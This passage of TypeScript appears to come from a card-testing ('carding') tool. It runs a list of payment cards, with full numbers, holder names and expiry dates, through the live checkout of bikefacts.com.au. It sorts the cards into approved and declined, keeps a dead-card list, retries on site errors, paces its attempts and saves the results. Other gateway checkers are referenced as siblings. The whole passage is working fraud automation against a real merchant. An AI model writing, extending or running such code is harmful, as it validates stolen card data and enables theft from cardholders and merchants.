      const statusSnap: any = fs.existsSync(BIKEFACTS_STATUS_FILE)
        ? JSON.parse(fs.readFileSync(BIKEFACTS_STATUS_FILE, 'utf-8'))
        : {};
      statusSnap.current = {
        index: i + 1,
        total: cards.length,
        card: `•••• ${card.card_number.slice(-4)}`,
        expiry: `${card.expiry_month}/${card.expiry_year}`,
        organisation: BIKEFACTS_TARGET_NAME,
      };
      statusSnap.timestamp = new Date().toISOString();
      safeWrite(BIKEFACTS_STATUS_FILE, statusSnap);
    } catch {}

    log(`Checking card •••• ${card.card_number.slice(-4)} (${card.expiry_month}/${card.expiry_year}) — ${i + 1}/${cards.length}`, 'info');

    const cardStart = Date.now();
    let result: BikefactsCheckResult | undefined;
    // Retry site-side 500s: transient windows of failure are common, so give
    // each card a couple of cool-down retries before recording the ERROR.
    for (let attempt = 0; attempt <= SITE_RETRY_ATTEMPTS; attempt++) {
      if (attempt > 0) {
        if (shuttingDown) break;
        log(`Site-side 500 — retry ${attempt}/${SITE_RETRY_ATTEMPTS} for card •••• ${card.card_number.slice(-4)} after ${SITE_RETRY_WAIT_MS / 1000}s cool-down`, 'warning');
        await new Promise(r => setTimeout(r, SITE_RETRY_WAIT_MS));
        if (shuttingDown) break;
      }
      result = await runBikefactsCheckout(card, opts);
      if (!isSiteError(result)) break;
    }
    result = result!;
    try {
      results.push(result);
      if (result.outcome === 'APPROVED') approved++;
      else if (result.outcome === 'DECLINED') {
        declined++;
        try { appendDeadCard(card); } catch {}
      } else if (result.outcome === 'TIMEOUT') timeoutCount++;
      const level: any =
        result.outcome === 'APPROVED' ? 'success' :
        (result.outcome === 'DECLINED' || result.outcome === 'TIMEOUT') ? 'warning' : 'error';
      log(`Card •••• ${result.card_last4}: ${result.outcome} — ${result.details}`, level);

      if (isSiteError(result)) {
        consecutiveSiteErrors++;
        if (consecutiveSiteErrors >= SITE_ERROR_LIMIT && i < cards.length - 1) {
          log(
            `Site-side HTTP 500 on ${consecutiveSiteErrors} consecutive submits — bikefacts.com.au payment endpoint is down. ` +
            `Stopping run: remaining ${cards.length - results.length} card(s) left untested (re-run when the site recovers).`,
            'error'
          );
          break;
        }
      } else {
        consecutiveSiteErrors = 0;
      }
    } catch (err: any) {
      const errMsg = err?.message || String(err);
      results.push({
        success: false,
        outcome: 'ERROR',
        target: BIKEFACTS_TARGET_ID,
        target_name: BIKEFACTS_TARGET_NAME,
        card_number: card.card_number,
        card_last4: card.card_number.slice(-4),
        card_number_masked: maskPan(card.card_number),
        cardholder_name: card.cardholder_name,
        expiry_month: card.expiry_month,
        expiry_year: card.expiry_year,
        details: errMsg,
        timestamp: new Date().toISOString(),
        transaction_date: new Date().toISOString(),
        duration: `${((Date.now() - cardStart) / 1000).toFixed(1)}s`,
        error: errMsg,
      });
      log(`Card •••• ${card.card_number.slice(-4)}: ERROR — ${errMsg}`, 'error');
    }

    try {
      const snap: any = fs.existsSync(BIKEFACTS_STATUS_FILE)
        ? JSON.parse(fs.readFileSync(BIKEFACTS_STATUS_FILE, 'utf-8'))
        : {};
      snap.completed = results.length;
      snap.approved = approved;
      snap.declined = declined;
      snap.results = results;
      snap.current = null;
      snap.timestamp = new Date().toISOString();
      safeWrite(BIKEFACTS_STATUS_FILE, snap);
    } catch {}
    try { safeWrite(BIKEFACTS_RESULTS_FILE, results); } catch {}

    if (i < cards.length - 1 && delayMs > 0) {
      await new Promise(r => setTimeout(r, delayMs));
    }
  }

  let finalLogs: any[] = [];
  try { finalLogs = JSON.parse(fs.readFileSync(BIKEFACTS_STATUS_FILE, 'utf-8')).logs || []; } catch {}
  safeWrite(BIKEFACTS_STATUS_FILE, {
    is_running: false,
    total: cards.length,
    completed: results.length,
    approved,
    declined,
    current: null,
    results,
    logs: finalLogs,
    timestamp: new Date().toISOString(),
  });
  try { safeWrite(BIKEFACTS_RESULTS_FILE, results); } catch {}

  log('═══════════════════════════════════════════════════════════', 'info');
  log(`BIKEFACTS CHECK COMPLETE — ${results.length} checked, ${approved} approved, ${declined} declined, ${timeoutCount} timeout`, 'info');
  log(`Results saved to: ${BIKEFACTS_RESULTS_FILE}`, 'info');
  log(`Status file: ${BIKEFACTS_STATUS_FILE}`, 'info');
}

// --- Entrypoint (mirrors payadvantage_checkout.ts / bpoint_checkout.ts) -----------
const isMainBf = import.meta.url === pathToFileURL(path.resolve(process.argv[1] || '')).href;
if (isMainBf) {
  runBfWorker().catch(err => {
    log(`BikeFacts worker crashed: ${err?.message || err}`, 'error');
    process.exit(1);
  });
}

